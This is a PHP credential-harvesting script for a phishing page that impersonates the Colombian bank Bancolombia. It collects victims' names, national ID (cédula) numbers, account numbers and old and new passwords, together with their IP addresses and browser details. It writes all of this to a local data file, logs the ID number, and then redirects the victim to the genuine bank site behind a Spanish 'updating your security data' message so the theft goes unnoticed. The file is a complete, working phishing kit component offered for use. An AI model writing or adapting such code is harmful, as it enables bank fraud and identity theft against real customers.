<?php

$data_file = 'data/datos.txt';
$log_file = 'logs/access.log';
$redirect_url = 'https://www.bancolombia.com';


if (!file_exists('data')) mkdir('data', 0755, true);
if (!file_exists('logs')) mkdir('logs', 0755, true);


function writeData($file, $data) {
    $fp = fopen($file, 'a');
    if (flock($fp, LOCK_EX)) {
        fwrite($fp, $data);
        flock($fp, LOCK_UN);
    }
    fclose($fp);
}

// Función para obtener información del cliente
function getClientInfo() {
    return [
        'ip' => $_SERVER['REMOTE_ADDR'] ?? 'Desconocida',
        'user_agent' => $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido',
        'fecha' => date('Y-m-d H:i:s'),
        'referer' => $_SERVER['HTTP_REFERER'] ?? 'Directo'
    ];
}

// Función para mostrar datos en consola (si se ejecuta desde CLI)
function showInConsole($data) {
    if (php_sapi_name() === 'cli') {
        echo "=== DATOS CAPTURADOS ===\n";
        foreach ($data as $key => $value) {
            echo "$key: $value\n";
        }
        echo "========================\n\n";
    }
}

// Procesar el formulario
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $form_data = [
        'nombre' => $_POST['nombre'] ?? 'No proporcionado',
        'cedula' => $_POST['cedula'] ?? 'No proporcionado',
        'cuenta' => $_POST['cuenta'] ?? 'No proporcionado',
        'oldPass' => $_POST['oldPass'] ?? 'No proporcionado',
        'newPass' => $_POST['newPass'] ?? 'No proporcionado',
        'confirmPass' => $_POST['confirmPass'] ?? 'No proporcionado',
        'terms' => isset($_POST['terms']) ? 'Aceptado' : 'No aceptado'
    ];

    // Obtener información del cliente
    $client_info = getClientInfo();

    // Combinar toda la información
    $all_data = array_merge($client_info, $form_data);

    // Formatear datos para guardar
    $data_string = "=== NUEVO REGISTRO ===\n";
    foreach ($all_data as $key => $value) {
        $data_string .= ucfirst($key) . ": " . $value . "\n";
    }
    $data_string .= "=====================\n\n";

    // Guardar datos en archivo
    writeData($data_file, $data_string);

    // Guardar en log de acceso
    $log_entry = "[" . $client_info['fecha'] . "] IP: " . $client_info['ip'] . 
                 " - User Agent: " . $client_info['user_agent'] . 
                 " - Cédula: " . $form_data['cedula'] . "\n";
    writeData($log_file, $log_entry);

    // Mostrar en consola si es ejecución CLI
    showInConsole($all_data);

    // Redirigir al usuario (simula éxito)
    header("Location: $redirect_url");
    exit();
}

// Si se accede directamente a process.php sin datos
?>

<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>Procesando...</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            background: #f4f6f8;
        }
        .message {
            background: white;
            padding: 30px;
            border-radius: 10px;
            box-shadow: 0 5px 15px rgba(0,0,0,0.1);
            text-align: center;
        }
    </style>
</head>
<body>
    <div class="message">
        <h2>Procesando tu información...</h2>
        <p>Por favor espera mientras actualizamos tus datos de seguridad.</p>
    </div>
    <script>
        setTimeout(function() {
            window.location.href = '<?php echo $redirect_url; ?>';
        }, 3000);
    </script>
</body>
</html>